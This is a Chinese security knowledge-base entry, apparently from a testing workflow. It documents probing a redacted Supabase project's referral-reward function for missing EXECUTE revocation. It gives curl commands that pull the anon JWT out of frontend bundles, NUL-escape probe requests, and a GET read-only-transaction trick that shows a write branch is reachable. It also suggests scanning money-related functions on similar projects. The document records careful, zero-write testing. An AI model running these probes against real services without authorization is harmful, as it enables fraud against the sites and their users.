# Supabase `public.process_bidirectional_reward`：全角色 EXECUTE 漏配 + 只读事务 25006 证明写分支真实可达

## 0. 一句话结论

Supabase 项目（ref `<REF>`）的资金返利写函数

```
public.process_bidirectional_reward(p_order_id, p_referee_id, p_referrer_id, p_reward_amount)
```

要拆成**三个互相独立**的结论，绝不能合并成一句「已可刷返利」：

| # | 结论 | 判据 |
|---|---|---|
| A · 权限面 | 既未对 `anon`、也未对 `authenticated` 做 `REVOKE EXECUTE` ⇒ 零账号（仅前端 bundle 的 anon JWT）与任意自助注册用户都能把调用送进函数体 | 全 NUL 探针 → `400 / 22P05`；同项目已 REVOKE 的函数 → `401 / 42501` |
| B · 写原语面 | 函数体内**确有 UPDATE 写语句，且它在业务校验之前就被调度执行** | **GET 形态（PostgREST 只读事务）→ `200 / 25006 read_only_sql_transaction`，错误文本明确是 `cannot execute UPDATE in a read-only transaction`** |
| C · 净效果面 | 该 UPDATE 执行完后才在天查 referrer 处 `RAISE ... P0001`，被函数体内的 `EXCEPTION` 捕获、回滚到 SAVEPOINT ⇒ **净写入 0** | POST 形态 §6 得到 `P0001`，且调用前后业务读口响应体 md5 逐字节相同 |

> **对历史表述的修正（重要）**
> 早期版本（finding 2174 / 2159，本条目第 1 版）写的是「函数体在查 referrer 处即中止」。该表述**因果顺序错误**：写语句（UPDATE）**先执行**，随后的业务异常被 `EXCEPTION` 整体回滚，所以从外部只看到「什么也没变」。
> 证伪方式：若改成只读事务调用，就应当先炸掉那条 UPDATE —— 实测确实是 `25006`，据此完成修正。

## 1. 与既有条目的关系（去重说明）

本条是 kb#27757（同一函数、同一漏洞面）的**合并刷新**，不是新漏洞：

| 来源 | 已证内容 |
|---|---|
| finding 2184 / 任务#211 | 全角色 EXECUTE 漏配（anon + authenticated 同获 `22P05`）；NUL 型零写入探针；错形参名 `404 PGRST202` 假阴性 |
| finding 2174 / 2159 | 自控 A/B + 自控 pending 单实调 → `200 + P0001`；前后业务读口 md5 不变（当时误读为「查 referrer 处即中止」） |
| **finding 2195 / 任务#197（本条核心新增）** | ① **GET 只读事务 `25006`** 判据，证明写分支真实存在且被调度；② anon 与 authenticated 双角色同判；③ 排除「SECURITY INVOKER + RLS 遮蔽」与「按 referrals 行 id 查 referrer」两种替代解释；④ 回读零净，坐实 EXCEPTION 回滚 |

同项目可复用的通用打法（跨条目）：
- kb#27291 — Supabase anon JWT 的 `PGRST202` 函数签名 oracle / `42703` 列名 oracle；
- kb#27680 — 43 函数清册 + `update_user_balance` 的 `delta=0` 零净判据与步参绑定 oracle；
- kb#27760 — 同项目 `update_card_balance` 的同型 NUL 判据。

**系统性信号（选点优先用）**：同项目里 `*balance*` / `*reward*` 资金语义写函数族普遍放行，而 `claim_*` / `create_*_order` 一族普遍 `401/42501`。遇到同类 Supabase 项目先扫资金函数族。

## 2. 前置条件

- 目标前端可达；从首页/登录页引用的 JS chunk **现取** anon JWT（随构建轮换，勿抄历史值）：

```bash
curl -sS --noproxy '*' "https://<FRONTEND>/" -o idx.html
grep -oE '/assets/[^"]+\.js|/static/[^"]+\.js|/_next/static/chunks/[^"]+\.js' idx.html | sort -u
curl -sS --noproxy '*' "https://<FRONTEND><chunk>" -o app.js
grep -oE 'eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9[A-Za-z0-9._-]+' app.js | sort -u
# 解 payload：{"iss":"supabase","ref":"<REF>","role":"anon","exp":<远期>}
```

- **一个自控 authenticated 会话**（角色二分 + 写分支判定都需要）。若站点有自研注册链（send-verification → 一次性邮箱取码 → verify-email → signup → login），可零成本现开；否则任意自控普通账号的 GoTrue 会话即可。
- **完全自控的业务对象**：自控 referee 用户、自控 pending 订单、自控 referrals 台账行。所有 id 只能是自己的；`p_reward_amount` 恒置 **0**。
- **必须直连**：`curl --noproxy '*'`（python 用 `urllib` + `ProxyHandler({})`）。走 mitm 代理会 TLS `unexpected eof`，是本类目标最常见的假阴性来源。
- `apikey` 与 `Authorization: Bearer` **两个头同时**带 JWT；POST 需要 `Content-Type: application/json`，GET 不要带 body。
- 串行 ≥2s，单函数 ≤3 发（避免 Supabase 边缘限流）。

```bash
SB=https://<REF>.supabase.co
ANON='<现取的 anon JWT>'; AUTH='<自控账号 JWT>'
AH=(-H "apikey: $ANON" -H 'Content-Type: application/json')
```

## 3. 真实签名（错了就是假阴性）

```
process_bidirectional_reward(p_order_id, p_referee_id, p_referrer_id, p_reward_amount)
```

- 签名必须来自**前端调用点 / bundle 字符串 / 资产库已捕获记录**，不要凭语义猜。
- 实测坑：用 `user_id` / `order_id` 这类"看起来合理"的名字 → `404 PGRST202`，会被误读成「函数不存在/无权」。**404 PGRST202 不是权限结论**；换真名后错误码立刻变成 `22P05`，那才是 ACL 证据。
- PostgREST 的 `PGRST202` 只回显**你传入的假名**，不吐真实形参列表 ⇒「错名试探」只能验证猜测，不能枚举未知签名。
- 四参均为 **integer**（投 UUID 得 `400 / 22P02` 可反证），GET 形态下 query string 直接写十进制数字即可。

## 4. 判据一：EXECUTE 归属（NUL/22P05，零执行零写入）

### 步骤 0：基线——authenticated JWT 有效

```http
GET /auth/v1/user HTTP/1.1
Host: <REF>.supabase.co
apikey: <ANON>
Authorization: Bearer <AUTH>
```

实测：`HTTP 200`，`{"id":"<AUTH_SUB>","aud":"authenticated","role":"authenticated","email":"<一次性邮箱>"}`

判读：排除后续 authenticated 侧 401 是 token 失效，而不是 ACL 拦截。

### 步骤 1：签名负控

```http
POST /rest/v1/rpc/process_bidirectional_reward HTTP/1.1
apikey: <ANON>
Authorization: Bearer <ANON>
Content-Type: application/json

{"zz_bogus":"\u0000"}
```

实测：

```json
HTTP 404
{"code":"PGRST202",
 "details":"Searched for the function public.process_bidirectional_reward with parameter zz_bogus ...",
 "message":"Could not find the function public.process_bidirectional_reward(zz_bogus) in the schema cache"}
```

判读：PostgREST 按「函数名 + 形参名集合」解析签名，`details` 只回显传入的假名。排除「对任何 JSON 都兜底放行」。

### 步骤 2：核心判据（anon）

```http
POST /rest/v1/rpc/process_bidirectional_reward HTTP/1.1
apikey: <ANON>
Authorization: Bearer <ANON>
Content-Type: application/json

{"p_order_id":"\u0000","p_referee_id":"\u0000","p_referrer_id":"\u0000","p_reward_amount":"\u0000"}
```

实测：

```json
HTTP 400
{"code":"22P05","details":"\\u0000 cannot be converted to text.","hint":null,
 "message":"unsupported Unicode escape sequence"}
```

判读：**没有 42501** ⇒ anon 已过 EXECUTE 检查；`22P05` 来自 PG 取值转换 ⇒ 已进入参数绑定；绑定失败 ⇒ 函数体零执行、零写入。

### 步骤 3：角色二分（authenticated）

同 URL 同 body，只把 `Authorization: Bearer` 换成 `AUTH` → 与步骤 2 **逐字节相同**的 `400 / 22P05`。

判读：`authenticated` 也未 REVOKE ⇒ **全角色**函数级授权漏配，而非仅 anon 的配置疏忽。

### 步骤 4：不可省的阴性对照（ACL 顺序）

用**完全相同的 NUL 探针**打同项目**已知被 REVOKE** 的函数：

```http
POST /rest/v1/rpc/claim_festival_campaign
{"p_campaign_id":"\u0000","p_user_id":"\u0000"}     → 401 {"code":"42501","message":"permission denied for function claim_festival_campaign"}

POST /rest/v1/rpc/claim_gpt365_pro20
{"p_order_id":"\u0000","p_override":"\u0000"}        → 401 {"code":"42501","message":"permission denied for function claim_gpt365_pro20"}
```

判读：同样的 `\u0000` 在这里**没有**变成 `22P05`，而是先被 ACL 拦下 ⇒ 检查顺序是 **EXECUTE → 参数取值转换**。没有这一步，`22P05` 也可以被解释成「权限判定发生在转换之后」，整个结论会塌。

## 5. 判据二（本条核心）：GET 只读事务 `25006` 证明写分支可达

### 原理

PostgREST 对 **GET / HEAD** 的 RPC 调用使用**只读事务**。函数体内一旦执行到写类语句（UPDATE / INSERT / DELETE，以及 `SELECT ... FOR UPDATE`、`nextval()` 等），PostgreSQL 会抛：

```
25006  read_only_sql_transaction
cannot execute UPDATE in a read-only transaction
```

`25006` 是 PG 侧错误码，PostgREST 原样透传；本例里它还被函数自身的 `EXCEPTION WHEN OTHERS` 捕获并包进自定义 JSON 信封（`success:false` + `error_detail`），所以 HTTP 状态仍是 200——**判据在 body 的 `error_detail`，不在状态码**。

### 请求（GET，参数走 query string，不带 body）

```http
GET /rest/v1/rpc/process_bidirectional_reward?p_order_id=<自控单>&p_referee_id=<自控B>&p_referrer_id=<自控A>&p_reward_amount=0 HTTP/2
Host: <REF>.supabase.co
apikey: <ANON>
Authorization: Bearer <AUTH>
```

实测：

```json
HTTP 200
{"success":false,"message":"Failed to process bidirectional reward",
 "error":"cannot execute UPDATE in a read-only transaction","error_detail":"25006"}
```

把 `Authorization: Bearer` 换成 `ANON` → **逐字节相同**的 25006 信封。

### 判读

- **写分支真实存在**：错误文本点名 `UPDATE`，说明函数体里确有一条 UPDATE；
- **写分支被真实调度**：PostgREST 只有把参数绑定完、进入函数体、执行到那条语句，才可能抛 25006 ⇒ UPDATE 位于「进入函数体后的第一段」，而不是死代码或在某个提前 RETURN 之后；
- **anon 与 authenticated 均可触达**这条写路径（双角色漏配再次独立成立）；
- 整个过程中 `p_reward_amount=0`、id 全为自控对象 ⇒ **没有任何真实写入**。

### 这条判据为什么值钱

它把一个原来只能靠**读源码 / 猜合法业务 id / 冒险真写**才能回答的问题，变成了**两发只读请求**就能回答的问题：

| 观察 | 结论 |
|---|---|
| GET → `25006`，错误文本点名 UPDATE/INSERT/DELETE | 函数体内确有写语句，且该参数路径下被执行到 |
| GET → `200` + 正常业务体 | 该参数路径**未触达**写语句（可能提前 return/条件分支），**不等于**函数只读 |
| GET → `401 / 42501` | EXECUTE 未放行，先解决权限面 |
| GET → `404 / PGRST202` | 形参名不对（GET 下同样按签名解析） |
| GET → `405` / 网关拒绝 | 该实例/网关不允许 GET 调 RPC，本判据不可用，回退到「POST + 零净回读」 |

## 6. 判据三：POST 下的 `P0001` + `EXCEPTION` 回滚 = 零净写入

### 请求（POST，读写事务）

```http
POST /rest/v1/rpc/process_bidirectional_reward HTTP/2
Host: <REF>.supabase.co
apikey: <ANON>
Authorization: Bearer <AUTH>
Content-Type: application/json

{"p_order_id":<自控单>,"p_referee_id":<自控B>,"p_referrer_id":<自控A>,"p_reward_amount":0}
```

实测：

```json
HTTP 200
{"success":false,"message":"Failed to process bidirectional reward",
 "error":"Referrer user not found: <自控A的users.id>","error_detail":"P0001"}
```

判读：已进入 PL/pgSQL 函数体，走到天查 referrer 的业务校验分支；`P0001` 是 `RAISE` 出来的自定义异常，被函数内 `EXCEPTION` 捕获后转成 200 + JSON。

### 两个必须做的替代解释排除

1. **SECURITY INVOKER + RLS 遮蔽？** 用 A 本人的 authenticated 会话（其 `users.id` 就是被 deny 的那个）调用，仍是同一条 `P0001` ⇒ A 在自己会话下明明能看见自己那行却仍 `not found` ⇒ 不是 RLS 遮蔽，而是函数实现里的查找条件不匹配。
2. **是不是按 `referrals` 台账行 id 查 referrer？** 把 `p_referrer_id` 换成 A 自控 referrals 行的 id（如 1979）→ 同样 `Referrer user not found: 1979` ⇒ 该实现**不按 referral 关系行 id 查**。

### 零净回读（决定性的一步）

对同一业务读口（如 `GET /api/users/referrals`，带自控会话 Cookie）在调用前后各取一次，比对响应体 md5：

```
调用前 18:22:43  md5 = 5a6409b80d80f195acb3e540173535fc
调用后 18:24:27  md5 = 5a6409b80d80f195acb3e540173535fc
balance=0  totalReferrals=1  totalCommission=0  pendingCommission=0  referrals[0].id=1979 status=pending
```

逐字节相同 ⇒ POST 事务内那条 UPDATE **确实执行过（否则不会有 25006）**，但被 `EXCEPTION` 回滚到 SAVEPOINT，**净写入 0**。

### 状态迁移的排除范式（别把超时当副作用）

自控订单从 `pending` 变成 `cancelled` 时，先算时间账再定罪：

- 建单时刻 `<T0>`，平台同型单创建响应回显 `paymentExpiresInSeconds ≈ 1472`（≈24.5 min）⇒ 到期 ≈ `<T0+24.5min>`；
- 若该到期时刻**早于**本轮首个 RPC，则状态迁移是支付窗口超时自动取消，与本调用无关；
- 再找一个同型历史自控单（同样 `cancelled` + `paymentExpiresInSeconds=0`）做先例对照。
- **不得**把这类状态迁移记作写副作用。

## 7. 判读表（速查）

| 观察 | 结论 |
|---|---|
| `400 / 22P05`（details 含 `cannot be converted to text` / `unsupported Unicode escape sequence`） | 该角色**已过 EXECUTE**；函数体未执行（零写入） |
| 同 `22P05` 出现在 anon **与** authenticated 两侧 | 全角色 EXECUTE 漏配（比只漏 anon 更重） |
| `401 / 42501` | 该函数已 REVOKE，漏洞不成立（同时是 ACL 顺序的对照） |
| `404 / PGRST202` | 形参名不匹配或函数不存在，**不能**当权限结论 |
| **GET 形态 `200` + `25006`** | **函数体内写语句真实存在且被调度执行（本条核心）** |
| GET 形态 `200` + 正常业务体 | 该参数路径未触达写语句，不等于函数只读 |
| POST 形态 `200` + `P0001` + 调用前后读口 md5 不变 | 写入已执行，但被函数内 `EXCEPTION` 整体回滚（净零） |
| POST 形态 `200` + `success:true` 或余额/台账变化 | 真实写入成立（最强，需自控对象闭环 + 可回滚） |

**常见误判**：把任何 400 都当 `22P05`。必须看 body 的 `code`/`details` 是否来自 PostgreSQL；前置网关或 JSON 解析层返回的 400 不构成 ACL 证据。同理，看到 `success:false` 不要立刻当「没打进去」——先看 `error_detail`：`P0001` 说明已进函数体，`25006` 说明已进到写语句。

## 8. 能力边界与证伪条件

**本条只证到**：写分支可达 + 双角色可执行 + EXCEPTION 回滚导致净写入 0。

**未证 / 不能宣称**：
- 未证可铸造返利或余额 —— referrer 查找的命中条件仍未判明（`users.id` 与 `referrals.id` 两种键都 `not found`）；
- 未做行级写效果验证（需另行授权的最小写入：自建可控对象 + 可回滚）；
- `p_reward_amount` 的精确类型只反证到 integer 族，未逐类型二分。

**证伪条件**：
- 同 URL 同 body 的 **GET 形态**返回 `25006` **以外**的错误或成功业务体 ⇒ 「写分支可达」判读作废；
- 用合法参数返回 `401/403 + 42501` ⇒ 「EXECUTE 漏配」作废；
- 找到能使 referrer 查找命中的自控键并观测到行级余额变化 ⇒ 从「净零」升级为「真实写入」。

## 9. 常见失败原因

1. `curl: (35) TLS unexpected eof` / `000`：走了代理 → 加 `--noproxy '*'` 或 `ProxyHandler({})`。
2. `404 PGRST202`：形参名不对（多/少/拼错）或函数确不存在 —— **换真实签名重打**，别急着下「无权」结论。这是本类目标最值钱的假阴性来源。
3. `401` 且无 `42501`：JWT 取错/过期；先跑步骤 0 或 `GET /auth/v1/settings` 验 key。
4. `401 42501`：函数已 REVOKE —— 正常阴性，不是请求写错。
5. `400` 但 code 不是 `22P05`：可能是前置层在解析 JSON；换 NUL 的其它写法或改用零净参数法（见 kb#27680 §4）。
6. **GET 调用被 405 / 网关挡住**：该实例不允许 GET 调 RPC，25006 判据不可用 → 回退到 POST + 零净回读，或换 HEAD。
7. **GET 返回 200 业务体就以为「函数只读」**：多数是参数路径没走到写分支（提前 return / 条件不满足）。换自控参数路径再试，或去前端 bundle 找调用点。
8. 只带 `apikey` 不带 `Authorization`：部分实例回 401，按本文双头写法。
9. 高频连发被限流：串行 ≥2s，单函数 ≤3 发；额度用尽即停，不要为了凑证据连打。
10. 把自控订单的 `pending → cancelled` 当成写副作用：先按 §6 的时间账 + 同型先例排除支付窗口超时。